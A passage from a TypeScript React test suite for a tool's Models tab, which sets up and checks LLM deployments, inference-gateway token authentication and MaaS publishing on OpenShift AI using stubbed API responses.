    const dialog = await screen.findByRole("dialog", { name: /Set up Qwen3.5 0.8B in dev again\?/ });
    fireEvent.click(within(dialog).getByRole("button", { name: "Set up again" }));
    await screen.findByRole("dialog", { name: "Set up Qwen3.5 0.8B in dev again" });
    expect(api.bodies["POST /api/resources/models/stream"]).toEqual([{ action: "setup", project: "dev", model: "qwen35-0-8b" }]);
  });

  it("read-only: a model without its token says a cluster-admin sets it up again", async () => {
    stubApi({ "/api/resources/status": status({ inferenceGateway: gateway, models: modelsStatus({ items: [model("dev")] }) }), "/api/resources/projects": { projects: ["dev"] } });
    render(<MemoryRouter initialEntries={["/test-resources?tab=models&project=dev"]}><QuickResourceCreator mutateBlocker={null} readBlocker="Read-only access" /></MemoryRouter>);
    const use = await screen.findByRole("region", { name: "Use it" });
    expect(within(use).queryByRole("button", { name: "Set up again to create its token" })).toBeNull();
    expect(within(use).getByText(/A cluster-admin sets it up again to create its token/)).toBeInTheDocument();
  });

  it("a model of a catalog name this tool did not set up: no commands; the dashboard's token for that deployment", async () => {
    stubApi({
      "/api/resources/status": status({ inferenceGateway: gateway, models: modelsStatus({ items: [model("dev", { managedByTool: false, tokenSecret: "default-name-qwen35-0-8b-sa", tokenServiceAccount: "qwen35-0-8b-sa" })] }) }),
      "/api/resources/projects": { projects: ["dev"] },
    });
    renderAt("/test-resources?tab=models&project=dev");
    const use = await screen.findByRole("region", { name: "Use it" });
    expect(within(use).getByText(/was not set up by this tool/)).toBeInTheDocument();
    expect(within(use).getByText(/the token the dashboard shows under Token authentication for that deployment/)).toBeInTheDocument();
    expect(within(use).queryByRole("button", { name: /Copy/ })).toBeNull();
    expect(within(use).queryByRole("button", { name: /Set up again/ })).toBeNull();
    expect(screen.queryByText(/whoami/)).toBeNull();
    expect(screen.queryByText(/oc get secret/)).toBeNull();
    expect(screen.queryByText(/"model":"qwen35-0-8b"/)).toBeNull();
  });

  it("a model without its token says to set it up again; one turned off says so", async () => {
    stubApi({
      "/api/resources/status": status({ inferenceGateway: gateway, models: modelsStatus({ items: [model("dev"), model("dev", { name: "qwen35-2b", displayName: "Qwen3.5 2B (CPU, tool calling)", tokenAuthOff: true, tokenSecret: "default-name-qwen35-2b-sa" })] }) }),
      "/api/resources/projects": { projects: ["dev"] },
    });
    const view = renderAt("/test-resources?tab=models&project=dev");
    const part = await screen.findByRole("listitem", { name: "Qwen3.5 0.8B (CPU)" });
    expect(within(part).getByText(/Set it up again to add the model's token/)).toBeInTheDocument();
    view.unmount();
    renderAt("/test-resources?tab=models&project=dev&model=qwen35-2b");
    const off = await screen.findByRole("listitem", { name: "Qwen3.5 2B (CPU, tool calling)" });
    expect(within(off).getByText(/Off: security.opendatahub.io\/enable-auth is "false"/)).toBeInTheDocument();
  });

  it("the setup confirmation lists the token objects", async () => {
    stubApi({ "/api/resources/status": status({ inferenceGateway: gateway }), "/api/resources/projects": { projects: ["dev"] }, ...routing });
    renderAt("/test-resources?tab=models&project=dev");
    // Set up waits (disabled) until it knows how the model is reached.
    expect(await screen.findByRole("radio", { name: /Through the cluster's default inference gateway/ })).toBeChecked();
    fireEvent.click(screen.getByRole("button", { name: "Set up Qwen3.5 0.8B in dev" }));
    const dialog = await screen.findByRole("dialog", { name: /Set up Qwen3.5 0.8B in dev\?/ });
    expect(within(dialog).getByText(/ServiceAccount/)).toHaveTextContent("ServiceAccount qwen35-0-8b-sa, Role qwen35-0-8b-view-role (get on this model only), RoleBinding qwen35-0-8b-view and token Secret default-name-qwen35-0-8b-sa");
    expect(within(dialog).queryByText(/No ServiceAccount, role or token is made/)).toBeNull();
  });
});

describe("Models tab", () => {
  it("names the address the gateway will get before it is set up", async () => {
    stubApi({ "/api/resources/status": status({ inferenceGateway: { deployed: false, ready: false, managedByTool: false, message: "Not set up", plannedUrl: "https://inference.apps.example.com" } }), "/api/resources/projects": { projects: ["dev"] } });
    renderAt("/test-resources?tab=models&project=dev");
    const gw = await screen.findByRole("listitem", { name: "Inference gateway" });
    expect(within(gw).getByText("https://inference.apps.example.com")).toBeInTheDocument();
    expect(within(gw).queryByText(/apps domain/)).toBeNull();
  });

  it("claims the token check only once the gateway's AuthPolicy is enforced", async () => {
    stubApi({ "/api/resources/status": status({ inferenceGateway: { ...gateway, authPolicy: "missing" } }), "/api/resources/projects": { projects: ["dev"] } });
    const view = renderAt("/test-resources?tab=models&project=dev");
    let gw = await screen.findByRole("listitem", { name: "Inference gateway" });
    expect(gw).toHaveTextContent("sends each call to its model and, once its AuthPolicy is enforced, checks the caller's OpenShift token.");
    expect(gw).not.toHaveTextContent("sends each call to its model, and checks the caller's OpenShift token.");
    view.unmount();
    stubApi({ "/api/resources/status": status({ inferenceGateway: gateway }), "/api/resources/projects": { projects: ["dev"] } });
    renderAt("/test-resources?tab=models&project=dev");
    gw = await screen.findByRole("listitem", { name: "Inference gateway" });
    expect(gw).toHaveTextContent("sends each call to its model, and checks the caller's OpenShift token.");
  });

  it("shows both parts with their details and how to call a ready model", async () => {
    stubApi({ "/api/resources/status": status({ inferenceGateway: { ...gateway, usedBy: ["dev/qwen35-0-8b"], teardownBlockedReason: "Models route through it: dev/qwen35-0-8b. Delete that model first." }, models: modelsStatus({ items: [model("dev", { hardwareProfile: "redhat-ods-applications/default-profile" })] }) }), "/api/resources/projects": { projects: ["dev"] } });
    renderAt("/test-resources?tab=models&project=dev");
    const gw = await screen.findByRole("listitem", { name: "Inference gateway" });
    expect(within(gw).getByText(/runs on a cloud load balancer, which costs money while it exists/)).toBeInTheDocument();
    expect(within(gw).getByText(/On: every call needs an OpenShift token/)).toBeInTheDocument();
    // The real address, not a placeholder.
    expect(within(gw).getAllByText(gateway.externalUrl!)[0]).toBeInTheDocument();
    expect(within(gw).queryByText(/apps domain/)).toBeNull();
    const part = screen.getByRole("listitem", { name: "Qwen3.5 0.8B (CPU)" });
    expect(within(part).getByRole("link", { name: /Open dev in the dashboard/ })).toHaveAttribute("href", "https://rh-ai.apps.example.com/ai-hub/models/deployments/internal/dev");
    expect(screen.getByRole("heading", { name: "Use it" })).toBeInTheDocument();
    // No token of its own yet: no commands (Set up again creates it).
    expect(screen.queryByText(/"model":"qwen35-0-8b"/)).toBeNull();
    // What the dashboard shows for it: the hardware profile, and why it lists no tokens.
    expect(within(part).getByText("redhat-ods-applications/default-profile")).toBeInTheDocument();
    expect(within(part).getByText(/Set it up again to add the model.s token/)).toBeInTheDocument();
    expect(within(part).getAllByText(/4 CPUs and 6 GiB of memory \(up to 8 GiB\)/)).not.toHaveLength(0);
    // In use: the gateway's Delete says why it is not available.
    fireEvent.click(within(gw).getByRole("button", { name: "Inference gateway actions" }));
    expect(await screen.findByRole("menuitem", { name: /Delete inference gateway/ })).toHaveAttribute("aria-disabled", "true");
  });

  it("Authorino without TLS: the gateway's authentication is not working, with RHOAI's commands for a cluster-admin", async () => {
    const cmds = "oc annotate service authorino-authorino-authorization -n openshift-operators \\\n  service.beta.openshift.io/serving-cert-secret-name=authorino-server-cert --overwrite";
    const warning = "Calls through the gateway can fail with HTTP 500: Authorino in openshift-operators doesn't serve TLS. A cluster-admin runs RHOAI's steps below.";
    stubApi({ "/api/resources/status": status({ inferenceGateway: { ...gateway, usedBy: ["dev/qwen35-0-8b"], warning, authorinoTlsOff: true, authorinoTlsCommands: cmds }, models: modelsStatus({ items: [model("dev")] }) }), "/api/resources/projects": { projects: ["dev"] } });
    renderAt("/test-resources?tab=models&project=dev");
    const gw = await screen.findByRole("listitem", { name: "Inference gateway" });
    expect(within(gw).getByText(/Not working as RHOAI sets it up: Authorino doesn't serve TLS/)).toBeInTheDocument();
    expect(within(gw).queryByText(/On: every call needs an OpenShift token/)).toBeNull();
    expect(within(gw).getByText("Calls through the gateway can fail with HTTP 500: Authorino in openshift-operators doesn't serve TLS.")).toBeInTheDocument();
    expect(within(gw).getByRole("button", { name: "Copy the commands for a cluster-admin" })).toBeInTheDocument();
    expect(gw.querySelector("#gateway-authorino-tls-commands-code")?.textContent).toBe(cmds);
  });

  it("a model published to MaaS: Use it points at the MaaS tab's commands, not the direct address, and says why", async () => {
    stubApi({
      "/api/resources/status": status({ inferenceGateway: gateway, models: modelsStatus({ items: [model("dev", { maasPublished: true })] }) }),
      "/api/resources/projects": { projects: ["dev"] },
      "/api/resources/maas": { platform: { deployed: true, ready: true, managedByTool: true }, parts: [], subscription: "rhoai-nightly-updater-subscription" },
    });
    renderAt("/test-resources?tab=models&project=dev");
    expect(await screen.findByRole("heading", { name: "Use it" })).toBeInTheDocument();
    expect(screen.getByText(/its direct address answers 404 until it is unpublished/)).toBeInTheDocument();
    expect(screen.queryByText(/"model":"qwen35-0-8b"/)).toBeNull();
    fireEvent.click(screen.getByRole("button", { name: "Use the MaaS tab's commands" }));
    expect(await screen.findByRole("heading", { name: "MaaS", level: 2 })).toBeInTheDocument();
  });

  it("Set up confirms what it creates and how the model is reached, then runs one streamed operation", async () => {
    const api = stubApi({
      "/api/resources/status": status({ inferenceGateway: gateway }),
      "/api/resources/projects": { projects: ["dev"] },
      ...routing,
      "POST /api/resources/models/stream": sse(
        { step: "check", status: "success", message: "Everything the parts need is there.", elapsedMs: 1 },
        { step: "model", status: "success", message: "Model applied.", elapsedMs: 4 },
        { step: "model-ready", status: "success", message: "Ready at https://inference.apps.example.com/dev/qwen35-0-8b.", elapsedMs: 5 },
        { step: "callable", status: "success", message: "Answers requests: a request for model \"qwen35-0-8b\" got 200.", elapsedMs: 6 },
        { step: "operation_complete", status: "success", message: "Qwen3.5 0.8B (CPU) is ready in dev.", elapsedMs: 7 },
      ),
    });
    renderAt("/test-resources?tab=models&project=dev");
    // The recommended way is chosen, and said why.
    expect(await screen.findByRole("radio", { name: /Through the cluster's default inference gateway/ })).toBeChecked();
    expect(screen.getByRole("radio", { name: /Through MaaS only/ })).toBeDisabled();
    expect(screen.getByText(/^Gateway openshift-ingress\/openshift-ai-inference is KServe.s default/)).toBeInTheDocument();
    fireEvent.click(screen.getByRole("button", { name: "Set up Qwen3.5 0.8B in dev" }));
    const dialog = await screen.findByRole("dialog", { name: /Set up Qwen3.5 0.8B in dev\?/ });
    expect(within(dialog).getByText(/Reached: through the cluster's default inference gateway/)).toBeInTheDocument();
    expect(within(dialog).getByText(/as a user would, and reports whether it answers/)).toBeInTheDocument();
    expect(within(dialog).getByText(/Creates Qwen3.5 0.8B \(CPU\), a chat model, in dev\./)).toBeInTheDocument();
    expect(within(dialog).getByText(/Token authentication, as the dashboard makes it/)).toBeInTheDocument();
    fireEvent.click(within(dialog).getByRole("button", { name: "Set up" }));
    const run = await screen.findByRole("dialog", { name: "Set up Qwen3.5 0.8B in dev" });
    expect(await within(run).findByText("Qwen3.5 0.8B (CPU) is ready in dev.")).toBeInTheDocument();
    expect(within(run).getByText("Check that it can be called")).toBeInTheDocument();
    expect(api.bodies["POST /api/resources/models/stream"]).toEqual([{ action: "setup", project: "dev", model: "qwen35-0-8b", exposure: "default-gateway" }]);
  });

  it("only inside the cluster: chosen explicitly, with its warning, and sent as the exposure", async () => {
    const api = stubApi({
      "/api/resources/status": status(),
      "/api/resources/projects": { projects: ["dev"] },
      "/api/resources/prerequisites": prereqReady,
      "/api/resources/models/exposures": exposures({ default: "", defaultReason: undefined, recommendGateway: true, recommendGatewayReason: "Set up the inference gateway (this tab's own part) to reach models from outside the cluster.",
        options: [{ ...viaGateway, available: false, reason: "Gateway openshift-ingress/openshift-ai-inference does not exist." }, exposures().options[2]] }),
      "POST /api/resources/models/stream": sse({ step: "operation_complete", status: "success", message: "done", elapsedMs: 1 }),
    });
    renderAt("/test-resources?tab=models&project=dev");
    expect(await screen.findByText("No gateway can carry this model yet")).toBeInTheDocument();
    // Nothing chosen: Set up says why.
    const setUp = screen.getByRole("button", { name: "Set up Qwen3.5 0.8B in dev" });
    expect(setUp).toHaveAttribute("aria-disabled", "true");
    // The gateway is its own part, with its own Set up; the alert offers it too.
    expect(screen.getAllByRole("button", { name: "Set up the inference gateway" }).length).toBeGreaterThanOrEqual(2);
    fireEvent.click(screen.getByRole("radio", { name: /Only inside the cluster/ }));
    expect(screen.getByText("Calls to the in-cluster address are not authenticated.")).toBeInTheDocument();
    fireEvent.click(screen.getByRole("button", { name: "Set up Qwen3.5 0.8B in dev" }));
    const dialog = await screen.findByRole("dialog", { name: /Set up Qwen3.5 0.8B in dev\?/ });
    fireEvent.click(within(dialog).getByRole("button", { name: "Set up" }));
    await screen.findByRole("dialog", { name: "Set up Qwen3.5 0.8B in dev" });
    expect(api.bodies["POST /api/resources/models/stream"]).toEqual([{ action: "setup", project: "dev", model: "qwen35-0-8b", exposure: "internal" }]);
  });

  it("a ready model says how it is reached, the name to send, and whether it can be called, with Check again", async () => {
    const m = model("dev", { tokenSecret: "default-name-qwen35-0-8b-sa", exposure: "default-gateway", gateway: "openshift-ingress/openshift-ai-inference", gatewayAuth: "enforced", servedName: "qwen35-0-8b",
      callCheck: { result: "route", ok: false, status: 404, message: "Nothing answers at https://inference.apps.example.com/dev/qwen35-0-8b/v1/chat/completions (404 without the model's own answer).", at: "2026-11-18T18:00:00Z" } });
    // The status read after the check carries its result.
    let checked = false;
    const answered = { ...m, callCheck: { result: "route", ok: true, status: 200, message: "Answers requests.", at: "2026-11-18T18:05:00Z" } } as typeof m;
    const api = stubApi({
      "/api/resources/status": () => jsonResponse(status({ inferenceGateway: gateway, models: modelsStatus({ items: [checked ? answered : m] }) })),
      "/api/resources/projects": { projects: ["dev"] }, ...routing,
      "POST /api/resources/models/stream": () => {
        checked = true;
        return sse({ step: "callable", status: "success", message: "Answers requests.", elapsedMs: 1 }, { step: "operation_complete", status: "success", message: "Answers requests.", elapsedMs: 2 })();
      },
    });
    renderAt("/test-resources?tab=models&project=dev");
    const part = await screen.findByRole("listitem", { name: "Qwen3.5 0.8B (CPU)" });
    expect(within(part).getByText(/Through the cluster's default inference gateway \(openshift-ingress\/openshift-ai-inference\)/)).toBeInTheDocument();
    expect(within(part).getByText("Cannot be called")).toBeInTheDocument();
    expect(within(part).getByText(/send exactly this as/)).toBeInTheDocument();
    expect(screen.getByText(/A 404 means one of two things/)).toBeInTheDocument();
    // Not callable is not Ready: the card needs attention, says so on top, and Use it warns.
    expect(within(part).getByText("Needs attention")).toBeInTheDocument();
    expect(within(part).getByText("Qwen3.5 0.8B is running but can't be called")).toBeInTheDocument();
    expect(screen.getByText("The last check got no answer; these commands will fail until it passes.")).toBeInTheDocument();
    expect(within(part).getByText(/^Checked /)).toBeInTheDocument();
    // Said once: the alert has the message and Check again; the row only the label and when.
    expect(within(part).getAllByText(/Nothing answers at https:/)).toHaveLength(1);
    const buttons = within(part).getAllByRole("button", { name: "Check again" });
    expect(buttons).toHaveLength(1);
    // Check again changes nothing: it runs in place, without a dialog.
    fireEvent.click(buttons[buttons.length - 1]);
    await vi.waitFor(() => expect(api.bodies["POST /api/resources/models/stream"]).toEqual([{ action: "check", project: "dev", model: "qwen35-0-8b" }]));
    expect(screen.queryByRole("dialog")).not.toBeInTheDocument();
    // The result appears on the model once the status is read again.
    expect(await within(part).findByText("Answers requests")).toBeInTheDocument();
    expect(within(part).queryByText("Cannot be called")).not.toBeInTheDocument();
  });

  it("the gateway names projects no model uses, and removes one after confirmation", async () => {
    const api = stubApi({
      "/api/resources/status": status({ inferenceGateway: { ...gateway, allowedProjects: ["openshift-ingress", "old"], unusedProjects: ["old"] } }),
      "/api/resources/projects": { projects: ["dev"] }, ...routing,
      "POST /api/resources/models/stream": sse({ step: "operation_complete", status: "success", message: "done", elapsedMs: 1 }),
    });
    renderAt("/test-resources?tab=models&project=dev");
    expect(await screen.findByText("The gateway accepts projects that don't use it")).toBeInTheDocument();
    fireEvent.click(screen.getByRole("button", { name: "Remove old from the inference gateway" }));
    const dialog = await screen.findByRole("dialog", { name: /Remove old from the inference gateway's projects\?/ });
    fireEvent.click(within(dialog).getByRole("button", { name: "Remove old" }));
    await screen.findByRole("dialog", { name: "Remove old from the gateway's projects" });
    expect(api.bodies["POST /api/resources/models/stream"]).toEqual([{ action: "disallow", project: "old" }]);
  });

  // Change 7: a project on the gateway's list that no longer exists is not
  // something to attend to: the next Models change takes it off (the ones
  // this tool added), and until then its row says so, with a Remove that
  // runs at once (it only narrows the list).
  it("a project that no longer exists is said plainly, with a one-click Remove", async () => {
    const api = stubApi({
      "/api/resources/status": status({ inferenceGateway: { ...gateway, allowedProjects: ["openshift-ingress", "e2e-v300", "theirs"], unusedProjects: ["e2e-v300", "theirs"], goneProjects: ["e2e-v300", "theirs"], addedProjects: ["e2e-v300"] } }),
      "/api/resources/projects": { projects: ["dev"] }, ...routing,
      "POST /api/resources/models/stream": sse({ step: "operation_complete", status: "success", message: "done", elapsedMs: 1 }),
    });
    renderAt("/test-resources?tab=models&project=dev");
    expect(await screen.findByText(/Project e2e-v300 no longer exists; it is removed from the gateway at the next Models change\./)).toBeInTheDocument();
    expect(screen.getByText(/Project theirs no longer exists; this tool has no record that it added it to the gateway/)).toBeInTheDocument();
    expect(screen.queryByText("The gateway accepts projects that don't use it")).not.toBeInTheDocument();
    expect(screen.queryByText(/needs attention/i)).not.toBeInTheDocument();
    fireEvent.click(screen.getByRole("button", { name: "Remove e2e-v300 from the inference gateway" }));
    await screen.findByRole("dialog", { name: "Remove e2e-v300 from the gateway's projects" });
    expect(api.bodies["POST /api/resources/models/stream"]).toEqual([{ action: "disallow", project: "e2e-v300" }]);
  });

  it("no room is no reason once the project has the model: its own pod holds the room, and its state says why it waits", async () => {
    stubApi({
      "/api/resources/status": status({ inferenceGateway: gateway, models: modelsStatus({ catalog: withRoom("qwen35-0-8b", "No worker seems to have room for the model."), items: [model("dev", { ready: false, message: "Starting vLLM" })] }) }),
      "/api/resources/projects": { projects: ["dev"] },
    });
    renderAt("/test-resources?tab=models&project=dev&model=qwen35-0-8b");
    expect(await screen.findAllByText(/Starting vLLM/)).not.toHaveLength(0);
    expect(screen.queryByText(/Cannot be set up now/)).not.toBeInTheDocument();
  });

  it("the picker shows what each model is for and reserves, and disables a model with no room, saying why", async () => {
    stubApi({
      "/api/resources/status": status({ inferenceGateway: gateway, models: modelsStatus({ catalog: withRoom("qwen35-2b", "No worker seems to have room for the model: it needs 4 CPUs and 10Gi of memory free.") }) }),
      "/api/resources/projects": { projects: ["dev"] },
    });
    renderAt("/test-resources?tab=models&project=dev");
    fireEvent.click(await screen.findByRole("button", { name: "Model" }));
    const smol = await screen.findByRole("option", { name: /SmolLM2 135M Instruct \(CPU\)/ });
    // What it is for, once: the use case the dashboard shows (no "Chat. For: Chat").
    expect(smol).toHaveTextContent("Chat (smoke test). Reserves 2 CPUs and 4 GiB of memory (up to 5 GiB). Downloads about 270 MB.");
    expect(screen.getByRole("option", { name: /Qwen3.5 0.8B/ })).toHaveTextContent(/^Qwen3.5 0.8B \(CPU\)Chat\. Reserves 4 CPUs/);
    expect(screen.getByRole("option", { name: /Granite Embedding/ })).toHaveTextContent("Embeddings, Semantic search; vectors of 768 numbers. Reserves");
    const qwen3 = screen.getByRole("option", { name: /Qwen3.5 2B/ });
    expect(qwen3).toHaveTextContent("Chat, Tool calling, Reasoning. Reserves");
    for (const o of screen.getAllByRole("option")) expect(o).not.toHaveTextContent("For:");
    expect(qwen3).toHaveTextContent("Cannot be set up now. No worker seems to have room for the model: it needs 4 CPUs and 10Gi of memory free.");
    expect(qwen3.closest("li")?.querySelector("button")).toBeDisabled();
  });

  it("a retired model is offered only where it is set up, with a note, and is never set up again", async () => {
    const retired: CatalogModel = { name: "qwen3-1-7b", displayName: "Qwen3 1.7B (CPU, tool calling)", uri: "hf://Qwen/Qwen3-1.7B:70d244cc86ccca08cf5af4e1e306ecf908b1ad5e", cpu: "4", memoryRequest: "12Gi", memory: "14Gi",
      type: "chat", toolCalling: true, useCase: "Chat, Tool calling, Reasoning", description: "A chat model that can call tools.", downloadSize: "4.1 GB", args: "--max-model-len 4096", retired: true };
    stubApi({
      "/api/resources/status": status({ inferenceGateway: gateway, models: modelsStatus({ catalog: [...catalog, retired], items: [model("dev", { name: "qwen3-1-7b", displayName: "Qwen3 1.7B (CPU, tool calling)" })] }) }),
      "/api/resources/projects": { projects: ["dev", "other"] },
      ...routing,
    });
    renderAt("/test-resources?tab=models&project=other");
    fireEvent.click(await screen.findByRole("button", { name: "Model" }));
    await screen.findByRole("option", { name: /SmolLM2/ });
    expect(screen.queryByRole("option", { name: /Qwen3 1.7B/ })).not.toBeInTheDocument();
    cleanup();
    renderAt("/test-resources?tab=models&project=dev&model=qwen3-1-7b");
    expect((await screen.findAllByText(/Retired from the catalog: this model can still be used, set up again here and deleted/)).length).toBeGreaterThan(0);
    // This tool's model of it is set up again in place: the token repair is offered, and says so.
    const use = await screen.findByRole("region", { name: "Use it" });
    expect(within(use).getByText(/set up again here in place, with the options of its catalog entry/)).toBeInTheDocument();
    expect(within(use).getByRole("button", { name: "Set up again to create its token" })).not.toHaveAttribute("aria-disabled", "true");
    fireEvent.click(await screen.findByRole("button", { name: "Model" }));
    expect(await screen.findByRole("option", { name: /Qwen3 1.7B/ })).toHaveTextContent("Retired from the catalog");
    cleanup();
    renderAt("/test-resources?tab=models&project=other&model=qwen3-1-7b");
    expect((await screen.findAllByText(/was retired from this tool's catalog, so it is not set up where this tool has no model of it/)).length).toBeGreaterThan(0);
    // No way to reach it is offered, and its setup is not offered either.
    expect(screen.queryByRole("radiogroup")).not.toBeInTheDocument();
  });

  it("choosing a model shows its part and sets up that one", async () => {
    const api = stubApi({
      "/api/resources/status": status({ inferenceGateway: gateway }),
      "/api/resources/projects": { projects: ["dev"] }, ...routing,
      "POST /api/resources/models/stream": sse({ step: "operation_complete", status: "success", message: "done", elapsedMs: 1 }),
    });
    renderAt("/test-resources?tab=models&project=dev");
    fireEvent.click(await screen.findByRole("button", { name: "Model" }));
    fireEvent.click(await screen.findByRole("option", { name: /Granite Embedding/ }));
    const part = await screen.findByRole("listitem", { name: "Granite Embedding English R2 (CPU)" });
    expect(within(part).getByText(/An embedding model: it turns text into vectors of 768 numbers/)).toBeInTheDocument();
    expect(within(part).getByText("--runner pooling --max-model-len 8192")).toBeInTheDocument();
    // One "Use case" row, as the dashboard names it; no "Type" and "For" saying the same twice.
    const details = part.querySelector<HTMLElement>('dl[aria-label="Model details"]')!;
    expect(within(details).getByText("Use case")).toBeInTheDocument();
    expect(within(details).getByText("Embeddings, Semantic search; vectors of 768 numbers")).toBeInTheDocument();
    expect(within(details).queryByText("Type")).toBeNull();
    expect(within(details).queryByText("For")).toBeNull();
    // Under the picker, the same single line.
    expect(screen.getAllByText(/^Embeddings, Semantic search; vectors of 768 numbers\. Reserves 2 CPUs/).length).toBeGreaterThan(0);
    fireEvent.click(screen.getByRole("button", { name: "Set up Granite Embedding English R2 in dev" }));
    const dialog = await screen.findByRole("dialog", { name: /Set up Granite Embedding English R2 in dev\?/ });
    fireEvent.click(within(dialog).getByRole("button", { name: "Set up" }));
    await screen.findByRole("dialog", { name: "Set up Granite Embedding English R2 in dev" });
    expect(api.bodies["POST /api/resources/models/stream"]).toEqual([{ action: "setup", project: "dev", model: "granite-embedding-english-r2", exposure: "default-gateway" }]);
  });

  it("a project with a published and an unpublished model: the MaaS pointer is only for the published one", async () => {
    const qwen3 = model("dev", { name: "qwen35-2b", displayName: "Qwen3.5 2B (CPU, tool calling)", url: "https://inference.apps.example.com/dev/qwen35-2b", maasPublished: true });
    const qwen25 = model("dev", { tokenSecret: "default-name-qwen35-0-8b-sa" });
    stubApi({
      "/api/resources/status": status({ inferenceGateway: gateway, models: modelsStatus({ items: [qwen25, qwen3] }) }),
      "/api/resources/projects": { projects: ["dev"] },
    });
    const view = renderAt("/test-resources?tab=models&project=dev&model=qwen35-2b");
    expect(await screen.findByRole("button", { name: "Use the MaaS tab's commands" })).toBeInTheDocument();
    expect(screen.getByText(/its direct address answers 404 until it is unpublished/)).toBeInTheDocument();
    // Its direct-address commands (tool calling, thinking) answer 404 meanwhile, so they are not shown.
    expect(screen.queryByText(/"tools":\[/)).toBeNull();
    expect(screen.queryByText(/Thinking is off by default/)).toBeNull();
    view.unmount();
    renderAt("/test-resources?tab=models&project=dev&model=qwen35-0-8b");
    expect(await screen.findByText(/"model":"qwen35-0-8b"/)).toBeInTheDocument();
    expect(screen.queryByRole("button", { name: "Use the MaaS tab's commands" })).toBeNull();
    expect(screen.queryByText(/answers 404/)).toBeNull();
  });

  it("Use it fits the model: embeddings, and Qwen3's tool calling and thinking", async () => {
    const qwen3 = model("dev", { name: "qwen35-2b", displayName: "Qwen3.5 2B (CPU, tool calling)", url: "https://inference.apps.example.com/dev/qwen35-2b", tokenSecret: "default-name-qwen35-2b-sa" });
    const granite = model("dev", { name: "granite-embedding-english-r2", displayName: "Granite Embedding English R2 (CPU)", url: "https://inference.apps.example.com/dev/granite-embedding-english-r2", tokenSecret: "default-name-granite-embedding-english-r2-sa" });
    stubApi({ "/api/resources/status": status({ inferenceGateway: gateway, models: modelsStatus({ items: [qwen3, granite] }) }), "/api/resources/projects": { projects: ["dev"] } });
    const view = renderAt("/test-resources?tab=models&project=dev&model=qwen35-2b");
    expect(await screen.findByText(/"chat_template_kwargs":\{"enable_thinking":true\}/)).toBeInTheDocument();
    expect(screen.getByText(/Thinking is off by default/)).toBeInTheDocument();
    expect(screen.getByText(/"stream":true/)).toBeInTheDocument();
    // Why: the cloud load balancer closes a connection that is silent for 60 s.
    expect(screen.getByText(/Requests that take longer than about a minute must stream/)).toHaveTextContent(
      'Requests that take longer than about a minute must stream ("stream": true), because the cloud load balancer closes a connection that sends nothing for 60 seconds (the AWS default).');
    expect(screen.getByText(/"tools":\[/)).toBeInTheDocument();
    view.unmount();
    renderAt("/test-resources?tab=models&project=dev&model=granite-embedding-english-r2");
    expect(await screen.findByText(/\/v1\/embeddings/)).toBeInTheDocument();
    expect(screen.queryByText(/v1\/chat\/completions/)).toBeNull();
    // An embedding request cannot stream, so the sentence is only for chat models.
    expect(screen.queryByText(/must stream/)).toBeNull();
  });

  it("a model no hardware profile fits says plainly what the dashboard shows for it", async () => {
    const qwen3 = model("dev", { name: "qwen35-2b", displayName: "Qwen3.5 2B (CPU, tool calling)" });
    const qwen25 = model("dev", { hardwareProfile: "redhat-ods-applications/default-profile" });
    stubApi({ "/api/resources/status": status({ inferenceGateway: gateway, models: modelsStatus({ items: [qwen25, qwen3] }) }), "/api/resources/projects": { projects: ["dev"] } });
    const view = renderAt("/test-resources?tab=models&project=dev&model=qwen35-2b");
    const part = await screen.findByRole("listitem", { name: "Qwen3.5 2B (CPU, tool calling)" });
    expect(within(part).getByText(/None fits: no hardware profile on this cluster allows 4 CPUs and 12 GiB of memory \(up to 14 GiB\), so the dashboard.s Deployments table shows/)).toBeInTheDocument();
    expect(within(part).getByText(/shows "No hardware profile" and the model.s details "Hardware profile: Unknown"/)).toBeInTheDocument();
    expect(within(part).getByText(/The model runs as set up/)).toBeInTheDocument();
    view.unmount();
    renderAt("/test-resources?tab=models&project=dev&model=qwen35-0-8b");
    const fits = await screen.findByRole("listitem", { name: "Qwen3.5 0.8B (CPU)" });
    expect(within(fits).getByText("redhat-ods-applications/default-profile")).toBeInTheDocument();
    expect(within(fits).queryByText(/Unknown/)).toBeNull();
  });

  it("a missing preset image offers the newest released image, which re-runs only the model", async () => {
    const api = stubApi({
      "/api/resources/status": status({ inferenceGateway: gateway, models: modelsStatus({ items: [model("dev", { ready: false, terminalError: true, presetImageMissing: true, waitingReason: "ErrImagePull", message: "ErrImagePull: manifest unknown" })] }) }),
      "/api/resources/projects": { projects: ["dev"] },
      "POST /api/resources/models/stream": sse({ step: "operation_complete", status: "success", message: "done", elapsedMs: 1 }),
    });
    renderAt("/test-resources?tab=models&project=dev");
    fireEvent.click(await screen.findByRole("button", { name: "Use the newest released Red Hat image" }));
    const dialog = await screen.findByRole("dialog", { name: /Use the newest released Red Hat image for Qwen3.5 0.8B in dev\?/ });
    fireEvent.click(within(dialog).getByRole("button", { name: "Use the released image" }));
    await screen.findByRole("dialog", { name: "Use the released image for Qwen3.5 0.8B in dev" });
    expect(api.bodies["POST /api/resources/models/stream"]).toEqual([{ action: "setup", project: "dev", model: "qwen35-0-8b", releasedImage: true }]);
  });

  it("a preset image that may be missing offers the released image as a possibility", async () => {
    stubApi({
      "/api/resources/status": status({ inferenceGateway: gateway, models: modelsStatus({ items: [model("dev", { ready: false, terminalError: true, presetImageMissing: true, presetImageUncertain: true, waitingReason: "ImagePullBackOff", message: "ImagePullBackOff: unauthorized ... manifest unknown" })] }) }),
      "/api/resources/projects": { projects: ["dev"] },
    });
    renderAt("/test-resources?tab=models&project=dev");
    expect(await screen.findByText("The cluster preset's image may not be published")).toBeInTheDocument();
    expect(screen.getByText(/Either the image is not published, or the node cannot use the source that has it yet/)).toBeInTheDocument();
    expect(screen.getByRole("button", { name: "Use the newest released Red Hat image" })).toBeInTheDocument();
  });

  it("the Overview lists Models with the same state as its tab", async () => {
    stubApi({ "/api/resources/status": status({ inferenceGateway: gateway, models: modelsStatus({ items: [model("dev")] }) }), "/api/resources/projects": { projects: ["dev"] } });
    renderAt("/test-resources");
    const table = await screen.findByRole("grid", { name: "Features" });
    const row = within(table).getByRole("link", { name: "Models" }).closest("tr")!;
    expect(within(row).getByText("Ready in dev")).toBeInTheDocument();
    expect(within(row).getByRole("link", { name: "Open models in the dashboard" })).toBeInTheDocument();
  });
});

describe("The projects the inference gateway allows (RHOAI's names list)", () => {
  const listed = (gw: InferenceGatewayState, projects: string[]): InferenceGatewayState => ({ ...gw, allowedProjects: ["openshift-ingress", ...projects] });
  // A model deployed from the dashboard in team, which the gateway does not list.
